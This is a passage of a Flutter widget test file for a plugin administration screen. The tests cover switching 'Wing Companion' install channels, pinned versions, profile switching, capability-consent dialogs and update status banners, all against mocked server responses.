      await tester.pumpAndSettle();
      expect(installCalls.single['repo'], WingPluginRelease.repository);
      expect(installCalls.single['force'], isTrue);
      expect(installCalls.single.containsKey('ref'), isFalse);
      expect(find.byKey(const ValueKey('wing-pinned-channel-notice')), findsNothing);
      expect(find.byKey(const ValueKey('plugin-update-status-banner')), findsOneWidget);
      expect(find.byKey(const ValueKey('plugin-update-indicator-success')), findsOneWidget);
      expect(find.text('Switched to GitHub main'), findsOneWidget);
      expect(find.textContaining('Now tracking GitHub main'), findsOneWidget);
      expect(find.byKey(const ValueKey('plugin-activation-receipt')), findsNothing);
      await tester.pump(pluginUpdateConfirmationDuration);
      await tester.pumpAndSettle();
      expect(find.byKey(const ValueKey('plugin-update-status-banner')), findsNothing);

      // Switch seamlessly from GitHub main -> Official Hermes catalog (catalog_name: wing, force: true).
      await tester.tap(find.byKey(const ValueKey('wing-channel-catalog')));
      await tester.pumpAndSettle();
      await tester.tap(find.byTooltip('Switch to Official catalog'));
      await tester.pumpAndSettle();
      expect(installCalls.last['catalog_name'], 'wing');
      expect(installCalls.last['force'], isTrue);
      expect(find.text('Switched to Official catalog'), findsOneWidget);
      await tester.pump(pluginUpdateConfirmationDuration);
      await tester.pumpAndSettle();
      expect(find.byKey(const ValueKey('plugin-update-status-banner')), findsNothing);

      // Toggle wing_a2ui on and wing_email off cleanly.
      final listScrollable = find.byType(Scrollable).first;
      await tester.scrollUntilVisible(
        find.byKey(const ValueKey('wing-toolset-email')),
        150,
        scrollable: listScrollable,
      );
      await tester.tap(find.byKey(const ValueKey('wing-toolset-a2ui')));
      await tester.pumpAndSettle();
      await tester.tap(find.byKey(const ValueKey('wing-toolset-email')));
      await tester.pumpAndSettle();
      expect(toolsetCalls, [('wing_a2ui', true), ('wing_email', false)]);

      // Ask Hermes for conversation.cards in chat.
      await tester.tap(find.byKey(const ValueKey('wing-cards-ask-chat')));
      await tester.pumpAndSettle();
      expect(askedChat, isNotNull);
      expect(askedChat!.owner.profileName, 'work');
      expect(askedChat!.prompt, contains('conversation.cards'));

      await tester.pumpWidget(const SizedBox.shrink());
      fixture.http.server.close();
    },
  );

  testWidgets(
    'Wing install channel dialog opens immediately and fills in the latest GitHub release badge on settlement',
    (tester) async {
      tester.view.physicalSize = const Size(390, 900);
      tester.view.devicePixelRatio = 1;
      addTearDown(tester.view.reset);

      final fixture = _FullPluginsFixture();
      fixture.installed.clear();
      fixture.catalogEntries = [
        {
          'name': 'wing',
          'title': 'Wing',
          'description': 'Extra features for Wing.',
          'tier': 'community',
          'version': '0.5.0',
          'sha': '02c889d23afc33f7c24f5dad2ac42fe61c96ccb0',
          'repo': WingPluginRelease.repository,
          'installed': false,
        },
      ];
      final releaseCompleter = Completer<WingPluginRelease>();

      await tester.pumpWidget(
        MaterialApp(
          theme: wingTheme(Brightness.light),
          home: MediaQuery(
            data: const MediaQueryData(textScaler: TextScaler.linear(1.8)),
            child: AdminPluginsPage(
              initialMarketTab: true,
              createSession: () => ProfilePluginsSession(
                fixture.http.server.profile('work'),
                readWingRelease: ({bool forceRefresh = false}) =>
                    releaseCompleter.future,
              ),
            ),
          ),
        ),
      );
      await tester.pumpAndSettle();

      await tester.tap(find.text('Wing Companion'));
      await tester.pump();
      await tester.pump();

      // Dialog renders immediately before GitHub release settles, with catalog v0.5.0 visible.
      expect(find.text('Install Wing Companion?'), findsOneWidget);
      expect(
        find.descendant(
          of: find.byKey(const ValueKey('wing-install-channel-catalog')),
          matching: find.text('v0.5.0'),
        ),
        findsOneWidget,
      );
      expect(
        find.descendant(
          of: find.byKey(const ValueKey('wing-install-channel-github')),
          matching: find.text('v0.6.1'),
        ),
        findsNothing,
      );

      // GitHub release settles -> v0.6.1 chip appears without overflow.
      releaseCompleter.complete(
        WingPluginRelease(
          WingPluginVersion.parse('0.6.1')!,
          '0c1919b111111111111111111111111111111111',
        ),
      );
      await tester.pumpAndSettle();
      expect(
        find.descendant(
          of: find.byKey(const ValueKey('wing-install-channel-github')),
          matching: find.text('v0.6.1'),
        ),
        findsOneWidget,
      );
      expect(tester.takeException(), isNull);

      await tester.pumpWidget(const SizedBox.shrink());
      fixture.http.server.close();
    },
  );

  testWidgets(
    'WingPluginSettingsCard lands in Market prefilled with Wing companion when uninstalled (narrowing out Wings) and waits cleanly when tapped mid-load',
    (tester) async {
      tester.view.physicalSize = const Size(390, 900);
      tester.view.devicePixelRatio = 1;
      addTearDown(tester.view.reset);

      final fixture = _FullPluginsFixture();
      fixture.installed.clear();
      fixture.catalogEntries = [
        {
          'name': 'wing',
          'title': 'Wing',
          'description': 'Extra features for Wing.',
          'tier': 'community',
          'version': '0.5.0',
          'sha': '02c889d23afc33f7c24f5dad2ac42fe61c96ccb0',
          'repo': WingPluginRelease.repository,
          'installed': false,
        },
        {
          'name': 'wings',
          'title': 'Wings',
          'description': 'A private WireGuard network.',
          'tier': 'community',
          'version': '0.3.1',
          'sha': 'ddeabd4e581b9f97eb5f77de430f7a43649a8025',
          'repo': 'https://github.com/e-shizz/wings',
          'installed': false,
        },
      ];

      await tester.pumpWidget(
        MaterialApp(
          theme: wingTheme(Brightness.dark),
          home: Scaffold(
            body: WingPluginSettingsCard(
              createPluginsSession: () =>
                  ProfilePluginsSession(fixture.http.server.profile('work')),
            ),
          ),
        ),
      );
      await tester.pumpAndSettle();

      expect(find.text('work · Not installed'), findsOneWidget);
      await tester.tap(find.byKey(const ValueKey('wing-plugin-settings-card')));
      await tester.pumpAndSettle();

      // Lands on Market tab with search prefilled to "Wing companion", showing only Wing Companion (not Wings).
      final searchField = tester.widget<TextField>(
        find.byKey(const ValueKey('plugin-market-search')),
      );
      expect(searchField.controller?.text, 'Wing companion');
      expect(find.text('Wing Companion'), findsOneWidget);
      expect(find.text('Wings'), findsNothing);

      await tester.pumpWidget(const SizedBox.shrink());

      // Case 2: Tapped while still loading when wing IS installed -> stays on Installed (Custom), never jumps to Market.
      final holdFirst = Completer<void>();
      final fixture2 = _FullPluginsFixture()..holdList = holdFirst;
      fixture2.installed
        ..clear()
        ..add({
          'key': 'wing',
          'name': 'wing',
          'source': 'user',
          'description': 'Wing Companion.',
          'status': 'enabled',
          'version': '0.6.2',
        });

      await tester.pumpWidget(
        MaterialApp(
          theme: wingTheme(Brightness.dark),
          home: Scaffold(
            body: WingPluginSettingsCard(
              createPluginsSession: () =>
                  ProfilePluginsSession(fixture2.http.server.profile('work')),
            ),
          ),
        ),
      );
      await tester.pump();
      await tester.tap(find.byKey(const ValueKey('wing-plugin-settings-card')));
      await tester.pump();
      await tester.pump(const Duration(milliseconds: 300));
      holdFirst.complete();
      await tester.pumpAndSettle();

      expect(find.byKey(const ValueKey('plugin-market-search')), findsNothing);
      expect(find.byKey(const ValueKey('plugin-row-wing')), findsOneWidget);
      expect(
        tester
            .widget<ChoiceChip>(
              find.byKey(const ValueKey('plugins-filter-custom')),
            )
            .selected,
        isTrue,
      );

      await tester.pumpWidget(const SizedBox.shrink());
      fixture.http.server.close();
      fixture2.http.server.close();
    },
  );

  testWidgets(
    'App settings Wing Companion preserves ServerConnectionScope and profile switching across Agent plugins, detail, and post-install detail',
    (tester) async {
      tester.view.physicalSize = const Size(390, 900);
      tester.view.devicePixelRatio = 1;
      addTearDown(tester.view.reset);

      final http = AdministrationFixture('Claw');
      final navigation = WorkspaceProfileNavigation();
      addTearDown(navigation.dispose);
      final status = ServerConnectionStatus('Claw');
      final connection = SavedConnection(
        id: 'claw',
        label: 'Claw',
        host: '127.0.0.1',
        port: 8642,
        apiKey: 'tok',
      );
      final profiles = [
        HermesProfile(name: 'butler', isDefault: true, displayName: 'Butler'),
        HermesProfile(
          name: 'personal',
          isDefault: false,
          displayName: 'Personal',
        ),
      ];
      var activeProfile = 'butler';
      final installedByProfile = <String, List<Map<String, dynamic>>>{
        'butler': [
          {
            'key': 'wing',
            'name': 'wing',
            'source': 'git',
            'description': 'Wing Companion.',
            'status': 'enabled',
            'version': '0.6.0',
            'installed_sha': '9257bed000000000000000000000000000000001',
            'pinned_sha': '9257bed000000000000000000000000000000001',
          },
        ],
        'personal': [],
      };
      Completer<void>? holdPersonalList;

      http.override = (method, path, query, body) async {
        final profile = query['profile'] ?? activeProfile;
        if (path == 'profiles') {
          return {
            'profiles': [
              {'name': 'butler', 'is_default': true},
              {'name': 'personal', 'is_default': false},
            ],
          };
        }
        if (path == 'profiles/active') {
          return {'current': activeProfile, 'active': activeProfile};
        }
        if (path == 'dashboard/plugins/catalog') {
          final hasWing =
              installedByProfile[profile]?.any((r) => r['key'] == 'wing') ??
              false;
          return {
            'entries': [
              {
                'name': 'wing',
                'title': 'Wing',
                'description': 'Extra features for Wing.',
                'tier': 'community',
                'version': '0.5.0',
                'sha': '02c889d23afc33f7c24f5dad2ac42fe61c96ccb0',
                'repo': WingPluginRelease.repository,
                'installed': hasWing,
              },
            ],
            'removed': [],
            'generated_at': '2026-12-14T12:00:00Z',
          };
        }
        if (path == 'config') {
          return {
            'plugins': {
              'entries': {
                'wing': {
                  'granted_capabilities': const ['conversation.cards'],
                },
              },
            },
          };
        }
        if (path == 'tools/toolsets') {
          return {
            'data': [
              {
                'name': 'wing_a2ui',
                'enabled': true,
                'configured': true,
                'platform': 'cli',
              },
              {
                'name': 'wing_email',
                'enabled': true,
                'configured': true,
                'platform': 'cli',
              },
            ],
          };
        }
        if (path == 'fs/read-text') {
          throw StateError('no sidecar');
        }
        throw StateError('Unexpected HTTP $method $path');
      };

      http.rpcOverride = (method, params) async {
        expect(method, 'plugins.manage');
        final profile = params['profile'] as String? ?? activeProfile;
        final action = params['action'] as String?;
        if (action == 'list') {
          final pendingList = holdPersonalList;
          if (profile == 'personal' && pendingList != null) {
            await pendingList.future;
          }
          final rows = installedByProfile[profile] ?? const [];
          return {
            'plugins': rows,
            'user_count': rows.length,
            'bundled_count': 0,
          };
        }
        if (action == 'auto_update') {
          return {'auto_apply': false, 'check_hours': 24};
        }
        if (action == 'inspect') {
          return {
            'ok': true,
            'agent': true,
            'agent_name': 'wing',
            'desktop': false,
            'sha': 'aa6c2ae000000000000000000000000000000002',
          };
        }
        if (action == 'install') {
          installedByProfile[profile] = [
            {
              'key': 'wing',
              'name': 'wing',
              'source': 'git',
              'description': 'Wing Companion.',
              'status': 'enabled',
              'version': '0.6.2',
              'installed_sha': 'aa6c2ae000000000000000000000000000000002',
              'pinned_sha': null,
            },
          ];
          return {
            'ok': true,
            'plugin_name': 'wing',
            'enabled': true,
            'restart_required': false,
            'gateway_reloaded': true,
          };
        }
        throw StateError('Unexpected RPC action: $action');
      };

      await tester.pumpWidget(
        StatefulBuilder(
          builder: (context, setState) => MaterialApp(
            theme: wingTheme(Brightness.dark),
            home: ServerConnectionScope(
              status: status,
              profileNavigation: navigation,
              onPickWorkspace: (anchor, {required mode}) async {
                final choice = await showWorkspacePicker(
                  anchor,
                  connections: [connection],
                  connectionId: connection.id,
                  profiles: profiles,
                  profileName: activeProfile,
                  busy: false,
                  mode: mode,
                );
                if (choice?.kind == WorkspaceChoiceKind.profile &&
                    choice?.id != null) {
                  await navigation.switchTo(choice!.id!, () async {
                    setState(() => activeProfile = choice.id!);
                    return true;
                  });
                }
              },
              child: Scaffold(
                body: WingPluginSettingsCard(
                  // Mirrors AppSettingsContent keying by (server, profileName):
                  // switching profiles must NOT tear down the pushed route.
                  key: ValueKey((http.server, activeProfile)),
                  createPluginsSession: () => ProfilePluginsSession(
                    http.server.profile(activeProfile),
                    readWingRelease: ({bool forceRefresh = false}) async =>
                        WingPluginRelease(
                          WingPluginVersion.parse('0.6.1')!,
                          '0c1919b111111111111111111111111111111111',
                        ),
                  ),
                ),
              ),
            ),
          ),
        ),
      );
      await tester.pumpAndSettle();

      // Open Agent plugins from App settings -> shows ServerConnectionLabel with live profile switcher.
      await tester.tap(find.byKey(const ValueKey('wing-plugin-settings-card')));
      await tester.pumpAndSettle();
      expect(find.byType(AdminPluginsPage), findsOneWidget);
      expect(find.byType(ServerConnectionLabel), findsOneWidget);
      expect(find.text('Claw / butler'), findsOneWidget);

      // Switch profile on Agent plugins from butler -> personal (where wing is not installed).
      await tester.tap(find.byKey(const ValueKey('workspace-picker-target')));
      await tester.pumpAndSettle();
      await tester.tap(find.byKey(const ValueKey('workspace-profile-personal')));
      await tester.pumpAndSettle();

      // Route stays open, rebinds to personal, and auto-opens Market prefilled with Wing companion.
      expect(find.byType(AdminPluginsPage), findsOneWidget);
      expect(find.text('Claw / personal'), findsOneWidget);
      expect(
        tester
            .widget<TextField>(find.byKey(const ValueKey('plugin-market-search')))
            .controller
            ?.text,
        'Wing companion',
      );
      expect(find.text('Wing Companion'), findsOneWidget);

      // Switch back to butler and open Wing detail page.
      await tester.tap(find.byKey(const ValueKey('workspace-picker-target')));
      await tester.pumpAndSettle();
      await tester.tap(find.byKey(const ValueKey('workspace-profile-butler')));
      await tester.pumpAndSettle();
      await tester.tap(find.byKey(const ValueKey('plugin-row-wing')));
      await tester.pumpAndSettle();

      // Detail page shows ServerConnectionLabel AND prominent installed version at the top.
      expect(find.byType(AdminPluginDetailPage), findsOneWidget);
      expect(find.byType(ServerConnectionLabel), findsOneWidget);
      expect(find.text('Claw / butler'), findsOneWidget);
      expect(
        find.byKey(const ValueKey('plugin-detail-installed-version')),
        findsOneWidget,
      );
      expect(
        tester
            .widget<Text>(
              find.byKey(const ValueKey('plugin-detail-installed-version')),
            )
            .data,
        'Installed v0.6.0 · Pinned · 9257bed',
      );
      expect(
        find.textContaining('Installed v0.6.0 (pinned to commit 9257bed)'),
        findsOneWidget,
      );

      // Switch profile directly from Wing detail page (butler -> personal) while holding personal's read.
      holdPersonalList = Completer<void>();
      await tester.tap(find.byKey(const ValueKey('workspace-picker-target')));
      await tester.pumpAndSettle();
      await tester.tap(find.byKey(const ValueKey('workspace-profile-personal')));
      await tester.pump();
      await tester.pump();
      expect(find.text('Claw / personal'), findsOneWidget);
      expect(
        find.byKey(const ValueKey('plugin-detail-loading-placeholder')),
        findsOneWidget,
      );
      expect(find.textContaining('is not installed'), findsNothing);

      // Release personal's read -> shows missing notice + direct Install Wing Companion action.
      holdPersonalList.complete();
      holdPersonalList = null;
      await tester.pumpAndSettle();
      expect(find.text('wing is not installed in personal.'), findsOneWidget);
      expect(
        find.byKey(const ValueKey('plugin-detail-install-wing')),
        findsOneWidget,
      );

      // Install Wing Companion directly into personal via GitHub main -> Deploy Wing pre-selects personal -> returns to personal detail with ServerConnectionLabel & v0.6.2.
      await tester.tap(find.byKey(const ValueKey('plugin-detail-install-wing')));
      await tester.pumpAndSettle();
      await tester.tap(find.byKey(const ValueKey('wing-install-channel-github')));
      await tester.pumpAndSettle();
      await tester.tap(find.byTooltip('Install Wing Companion'));
      await tester.pumpAndSettle();
      expect(find.text('Deploy Wing'), findsOneWidget);
      expect(find.text('1 of 2 selected'), findsOneWidget);
      await tester.tap(find.byKey(const ValueKey('plugin-deploy-confirm')));
      await tester.pumpAndSettle();
      expect(find.text('Deployed to 1 profile'), findsOneWidget);
      await tester.tap(find.byKey(const ValueKey('plugin-deploy-close')));
      await tester.pumpAndSettle();

      expect(find.byType(AdminPluginDetailPage), findsOneWidget);
      expect(find.byType(ServerConnectionLabel), findsOneWidget);
      expect(find.text('Claw / personal'), findsOneWidget);
      expect(
        tester
            .widget<Text>(
              find.byKey(const ValueKey('plugin-detail-installed-version')),
            )
            .data,
        'Installed v0.6.2 · GitHub main · aa6c2ae',
      );

      await tester.pumpWidget(const SizedBox.shrink());
      http.server.close();
    },
  );

  testWidgets(
    'Switching Wing from Pinned to GitHub main removes pin before installing unpinned main, restores toolsets, and fails truthfully if server stays pinned',
    (tester) async {
      tester.view.physicalSize = const Size(390, 900);
      tester.view.devicePixelRatio = 1;
      addTearDown(tester.view.reset);

      final fixture = _FullPluginsFixture();
      var pinnedInMetadata = true;
      var cardsGranted = true;
      var a2uiEnabled = true;
      var emailEnabled = true;
      final rpcSequence = <String>[];
      final toolsetWrites = <(String, bool)>[];
      var wingRow = <String, dynamic>{
        'key': 'wing',
        'name': 'wing',
        'source': 'git',
        'description': 'Wing Companion.',
        'status': 'enabled',
        'version': '0.6.0',
        'installed_sha': '9257bed000000000000000000000000000000001',
        'pinned_sha': '9257bed000000000000000000000000000000001',
      };
      fixture.installed
        ..clear()
        ..add(wingRow);

      final baseHttp = fixture.http.override!;
      fixture.http.override = (method, path, query, body) async {
        if (method == 'GET' && path == 'config') {
          return {
            'plugins': {
              'entries': {
                'wing': {
                  'granted_capabilities': [
                    if (cardsGranted) 'conversation.cards',
                  ],
                },
              },
            },
          };
        }
        if (method == 'GET' && path == 'tools/toolsets') {
          return {
            'data': [
              {
                'name': 'wing_a2ui',
                'enabled': a2uiEnabled,
                'configured': true,
                'platform': 'cli',
              },
              {
                'name': 'wing_email',
                'enabled': emailEnabled,
                'configured': true,
                'platform': 'cli',
              },
            ],
          };
        }
        if (method == 'PUT' && path.startsWith('tools/toolsets/')) {
          final name = path.substring('tools/toolsets/'.length);
          final enabled = body?['enabled'] == true;
          toolsetWrites.add((name, enabled));
          if (name == 'wing_a2ui') a2uiEnabled = enabled;
          if (name == 'wing_email') emailEnabled = enabled;
          return {'ok': true};
        }
        return baseHttp(method, path, query, body);
      };

      // Simulate stock Hermes's exact _install_plugin_core pin-retention rule:
      // calling install(repo: ..., force: true) without remove keeps the old
      // pinned commit and version! Only remove clears the pin metadata first.
      final baseRpc = fixture.http.rpcOverride!;
      var forceStubbornPin = false;
      fixture.http.rpcOverride = (method, params) async {
        if (method == 'plugins.manage') {
          final action = params['action'] as String?;
          if (action == 'remove') {
            rpcSequence.add('remove');
            if (!forceStubbornPin) {
              pinnedInMetadata = false;
            }
            cardsGranted = false;
            a2uiEnabled = false;
            fixture.installed.clear();
            return {'ok': true, 'name': 'wing'};
          }
          if (action == 'install') {
            rpcSequence.add('install');
            if (pinnedInMetadata &&
                params['ref'] == null &&
                params['catalog_name'] == null) {
              // Stock Hermes silently re-pins to the old commit!
              fixture.installed
                ..clear()
                ..add(wingRow);
            } else {
              wingRow = {
                ...wingRow,
                'version': '0.6.2',
                'catalog_name': null,
                'catalog_tier': null,
                'installed_sha': 'aa6c2ae000000000000000000000000000000002',
                'pinned_sha': null,
              };
              fixture.installed
                ..clear()
                ..add(wingRow);
            }
            return {
              'ok': true,
              'plugin_name': 'wing',
              'enabled': true,
              'restart_required': false,
              'gateway_reloaded': true,
            };
          }
        }
        return baseRpc(method, params);
      };

      final session = ProfilePluginsSession(
        fixture.http.server.profile('work'),
        readWingRelease: ({bool forceRefresh = false}) async =>
            WingPluginRelease(
              WingPluginVersion.parse('0.6.1')!,
              '0c1919b111111111111111111111111111111111',
            ),
      );
      await session.refresh();

      await tester.pumpWidget(
        MaterialApp(
          theme: wingTheme(Brightness.dark),
          home: AdminPluginDetailPage(session: session, pluginKey: 'wing'),
        ),
      );
      await tester.pumpAndSettle();

      expect(
        tester
            .widget<Text>(
              find.byKey(const ValueKey('plugin-detail-installed-version')),
            )
            .data,
        'Installed v0.6.0 · Pinned · 9257bed',
      );

      // Counterexample first: if a server stubbornly leaves wing pinned,
      // switchWingChannel MUST fail truthfully instead of showing success.
      forceStubbornPin = true;
      await tester.tap(find.byKey(const ValueKey('wing-channel-github')));
      await tester.pumpAndSettle();
      expect(
        find.textContaining('removes the pinned copy and reinstalls wing unpinned'),
        findsOneWidget,
      );
      await tester.tap(find.byTooltip('Switch to GitHub main'));
      await tester.pumpAndSettle();
      expect(find.text('Switched to GitHub main'), findsNothing);
      expect(
        find.textContaining('Hermes left wing on Pinned (v0.6.0) instead of GitHub main'),
        findsOneWidget,
      );

      // Real stock Hermes path: remove clears pin metadata -> install clones unpinned v0.6.2.
      forceStubbornPin = false;
      rpcSequence.clear();
      await tester.tap(find.byKey(const ValueKey('wing-channel-github')));
      await tester.pumpAndSettle();
      await tester.tap(find.byTooltip('Switch to GitHub main'));
      await tester.pumpAndSettle();

      expect(rpcSequence, ['remove', 'install']);
      expect(
        tester
            .widget<Text>(
              find.byKey(const ValueKey('plugin-detail-installed-version')),
            )
            .data,
        'Installed v0.6.2 · GitHub main · aa6c2ae',
      );
      expect(find.byKey(const ValueKey('wing-pinned-channel-notice')), findsNothing);
      expect(find.text('Switched to GitHub main'), findsOneWidget);
      expect(
        find.textContaining('Re-approve conversation.cards under Chat cards below'),
        findsOneWidget,
      );
      // wing_a2ui was disabled by remove and automatically restored.
      expect(toolsetWrites, [('wing_a2ui', true)]);
      expect(a2uiEnabled, isTrue);

      await tester.pump(pluginUpdateConfirmationDuration);
      await tester.pumpWidget(const SizedBox.shrink());
      session.dispose();
      fixture.http.server.close();
    },
  );

  testWidgets(
    'AdminPluginsPage uses StudioOperationBanner for update_all, review update, and source inspect',
    (tester) async {
      tester.view.physicalSize = const Size(390, 844);
      tester.view.devicePixelRatio = 1;
      addTearDown(tester.view.reset);

      final fixture = _FullPluginsFixture()..updateNeedsConsent = true;
      Completer<void>? holdUpdateAll;
      Completer<void>? holdInspect;
      var failUpdateAll = false;
      final baseRpc = fixture.http.rpcOverride!;
      fixture.http.rpcOverride = (method, params) async {
        final action = params['action'];
        if (action == 'update_all') {
          if (holdUpdateAll != null) {
            await holdUpdateAll.future;
          }
          if (failUpdateAll) {
            throw StateError('Update service unavailable');
          }
          return {
            'results': [
              {'name': 'meshy', 'status': 'needs_review', 'detail': 'Adds tools'},
            ],
            'skipped': <Map<String, dynamic>>[],
            'current': 1,
          };
        }
        if (action == 'inspect' && holdInspect != null) {
          await holdInspect.future;
        }
        return baseRpc(method, params);
      };

      await tester.pumpWidget(
        MaterialApp(
          theme: wingTheme(Brightness.dark),
          home: AdminPluginsPage(
            createSession: () =>
                ProfilePluginsSession(fixture.http.server.profile('work')),
          ),
        ),
      );
      await tester.pumpAndSettle();

      // 1. Update installed plugins: frame-0 pulsating banner (no progress ring),
      // settles to green confirmation keeping maintenance rows below, and auto-dismisses after 5s.
      holdUpdateAll = Completer<void>();
      await tester.tap(find.byTooltip('Update installed plugins'));
      await tester.pump();
      expect(find.byKey(const ValueKey('studio-operation-banner')), findsOneWidget);
      expect(find.byKey(const ValueKey('studio-operation-pulse-box')), findsOneWidget);
      expect(find.text('Updating installed plugins…'), findsOneWidget);
      expect(
        find.descendant(
          of: find.byKey(const ValueKey('studio-operation-banner')),
          matching: find.byType(CircularProgressIndicator),
        ),
        findsNothing,
      );
      holdUpdateAll.complete();
      holdUpdateAll = null;
      await tester.pumpAndSettle();
      expect(find.byKey(const ValueKey('studio-operation-banner')), findsOneWidget);
      expect(
        find.byKey(const ValueKey('studio-operation-success-icon')),
        findsOneWidget,
      );
      expect(find.text('0 updated · 1 already current'), findsOneWidget);
      expect(find.byKey(const ValueKey('maintenance-review-meshy')), findsOneWidget);
      await tester.pump(studioOperationConfirmationDuration);
      await tester.pumpAndSettle();
      expect(find.byKey(const ValueKey('studio-operation-banner')), findsNothing);
      expect(find.byKey(const ValueKey('maintenance-review-meshy')), findsOneWidget);

      // 2. Maintenance review update: pulses while fetching, pauses for consent,
      // resumes pulsing on approval, settles green without snackbar, auto-dismisses after 5s.
      fixture.holdUpdate = Completer<void>();
      await tester.tap(find.byKey(const ValueKey('maintenance-review-meshy')));
      await tester.pump();
      expect(find.byKey(const ValueKey('studio-operation-pulse-box')), findsOneWidget);
      expect(find.text('Updating meshy…'), findsOneWidget);
      fixture.holdUpdate!.complete();
      fixture.holdUpdate = null;
      await tester.pumpAndSettle();
      expect(find.text('Review new capabilities'), findsOneWidget);
      expect(
        find.byKey(const ValueKey('studio-operation-settled-box')),
        findsOneWidget,
      );
      expect(find.text('Review required'), findsOneWidget);

      fixture.holdUpdate = Completer<void>();
      await tester.tap(find.byTooltip('Accept capabilities and update'));
      await tester.pump();
      await tester.pump();
      expect(find.byKey(const ValueKey('studio-operation-pulse-box')), findsOneWidget);
      expect(find.text('Applying update…'), findsOneWidget);
      fixture.holdUpdate!.complete();
      fixture.holdUpdate = null;
      await tester.pumpAndSettle();
      expect(
        find.byKey(const ValueKey('studio-operation-success-icon')),
        findsOneWidget,
      );
      expect(find.byType(SnackBar), findsNothing);
      await tester.pump(studioOperationConfirmationDuration);
      await tester.pumpAndSettle();
      expect(find.byKey(const ValueKey('studio-operation-banner')), findsNothing);

      // 3. Failure clears banner cleanly without false green confirmation.
      failUpdateAll = true;
      await tester.tap(find.byTooltip('Update installed plugins'));
      await tester.pumpAndSettle();
      expect(find.byKey(const ValueKey('studio-operation-banner')), findsNothing);
      expect(find.textContaining('could not be confirmed'), findsOneWidget);
      failUpdateAll = false;
      await pullToRefresh(tester, settle: true);

      // 4. Market catalog inspect: frame-0 pulsating banner clears before inspect dialog opens.
      await tester.tap(find.byKey(const ValueKey('plugins-tab-market')));
      await tester.pumpAndSettle();
      holdInspect = Completer<void>();
      await tester.tap(find.byKey(const ValueKey('catalog-entry-obsidian-notes')));
      await tester.pump();
      expect(find.byKey(const ValueKey('studio-operation-pulse-box')), findsOneWidget);
      expect(find.text('Inspecting Obsidian Notes…'), findsOneWidget);
      holdInspect.complete();
      holdInspect = null;
      await tester.pumpAndSettle();
      expect(find.byKey(const ValueKey('studio-operation-banner')), findsNothing);
      expect(find.text('Agent plugin half: ready to install (obsidian-notes).'), findsOneWidget);
      await tester.tap(find.byTooltip('Cancel install'));
      await tester.pumpAndSettle();

      expect(tester.takeException(), isNull);
      await tester.pumpWidget(const SizedBox.shrink());
      fixture.http.server.close();
    },
  );

  testWidgets(
    'Market inspect dialog displays declared capabilities and sends capability_consent on confirm',
    (tester) async {
      const inspectedSha = 'obs9876543210abcdef01234567890abcdef1234';
      const capHash = 'hash-obsidian-caps-01';
      final fixture = _FullPluginsFixture();
      final baseRpc = fixture.http.rpcOverride!;
      final installCalls = <Map<String, dynamic>>[];
      fixture.http.rpcOverride = (method, params) async {
        if (params['action'] == 'inspect') {
          return {
            'ok': true,
            'agent': true,
            'desktop': false,
            'agent_name': 'obsidian-notes',
            'sha': inspectedSha,
            'capabilities': {
              'declared': ['conversation.cards', 'llm.side_question'],
              'hash': capHash,
              'descriptions': {
                'conversation.cards':
                    'Post display-only cards into your conversations.',
                'llm.side_question':
                    'Ask your agent a short question after each turn.',
              },
            },
            'warnings': <String>[],
          };
        }
        if (params['action'] == 'install') {
          installCalls.add({...params});
        }
        return baseRpc(method, params);
      };

      await tester.pumpWidget(
        MaterialApp(
          theme: wingTheme(Brightness.dark),
          home: AdminPluginsPage(
            initialMarketTab: true,
            createSession: () =>
                ProfilePluginsSession(fixture.http.server.profile('work')),
          ),
        ),
      );
      await tester.pumpAndSettle();

      await tester.tap(
        find.byKey(const ValueKey('catalog-entry-obsidian-notes')),
      );
      await tester.pumpAndSettle();

      expect(
        find.byKey(const ValueKey('plugin-inspect-capabilities')),
        findsOneWidget,
      );
      expect(find.text('Declared capabilities (2)'), findsOneWidget);
      expect(find.text('conversation.cards'), findsOneWidget);
      expect(
        find.text('Post display-only cards into your conversations.'),
        findsOneWidget,
      );
      expect(find.text('llm.side_question'), findsOneWidget);
      expect(
        find.text('Ask your agent a short question after each turn.'),
        findsOneWidget,
      );

      // Cancel sends no install.
      await tester.tap(find.byTooltip('Cancel install'));
      await tester.pumpAndSettle();
      expect(installCalls, isEmpty);

      // Confirm opens Deploy with approved capabilities and forwards capability_consent.
      await tester.tap(
        find.byKey(const ValueKey('catalog-entry-obsidian-notes')),
      );
      await tester.pumpAndSettle();
      await tester.tap(find.byTooltip('Install plugin'));
      await tester.pumpAndSettle();

      expect(
        find.byKey(const ValueKey('plugin-deploy-capabilities-summary')),
        findsOneWidget,
      );
      expect(find.text('Approved capabilities (2)'), findsOneWidget);
      await tester.tap(find.byKey(const ValueKey('plugin-deploy-confirm')));
      await tester.pumpAndSettle();

      expect(installCalls, hasLength(1));
      expect(installCalls.single['inspected_sha'], inspectedSha);
      expect(installCalls.single['capability_consent'], {
        'sha': inspectedSha,
        'hash': capHash,
      });

      expect(tester.takeException(), isNull);
      await tester.pumpWidget(const SizedBox.shrink());
      fixture.http.server.close();
    },
  );

  testWidgets(
    'AdminPluginDetailPage surfaces hot-reload receipt fields and confirms forced disable on remote-profile refusal',
    (tester) async {
      final fixture = _FullPluginsFixture();
      final baseRpc = fixture.http.rpcOverride!;
      final toggleCalls = <Map<String, dynamic>>[];
      Completer<void>? forceDisableGate;
      fixture.http.rpcOverride = (method, params) async {
        if (params['action'] == 'update') {
          return {
            'ok': true,
            'name': 'meshy',
            'unchanged': false,
            'restart_required': false,
            'gateway_reloaded': true,
            'platforms_restarted': ['telegram'],
            'activation': {
              'live_now': {
                'dashboard_apis': ['meshy'],
              },
              'dashboard_api_failed': ['legacy-api'],
            },
          };
        }
        if (params['action'] == 'toggle') {
          toggleCalls.add({...params});
          if (params['enable'] == false && params['force'] != true) {
            throw JsonRpcError(
              'plugins.manage',
              "Cannot disable plugin 'meshy' while it is running profile 'cloud-bot' elsewhere. "
              "Turn it off for profile 'cloud-bot' first, or pass --force.",
              code: 5026,
            );
          }
          if (forceDisableGate != null) {
            await forceDisableGate.future;
          }
        }
        return baseRpc(method, params);
      };

      final session = ProfilePluginsSession(
        fixture.http.server.profile('work'),
      );
      await session.refresh();

      await tester.pumpWidget(
        MaterialApp(
          theme: wingTheme(Brightness.dark),
          home: AdminPluginDetailPage(session: session, pluginKey: 'meshy'),
        ),
      );
      await tester.pumpAndSettle();

      // 1. Trigger update and verify platforms_restarted, live dashboard_apis, and dashboard_api_failed render.
      await tester.tap(find.byKey(const ValueKey('plugin-detail-update-row')));
      await tester.pumpAndSettle();
      final receiptCard = find.byKey(const ValueKey('plugin-activation-receipt'));
      expect(receiptCard, findsOneWidget);
      expect(
        find.descendant(
          of: receiptCard,
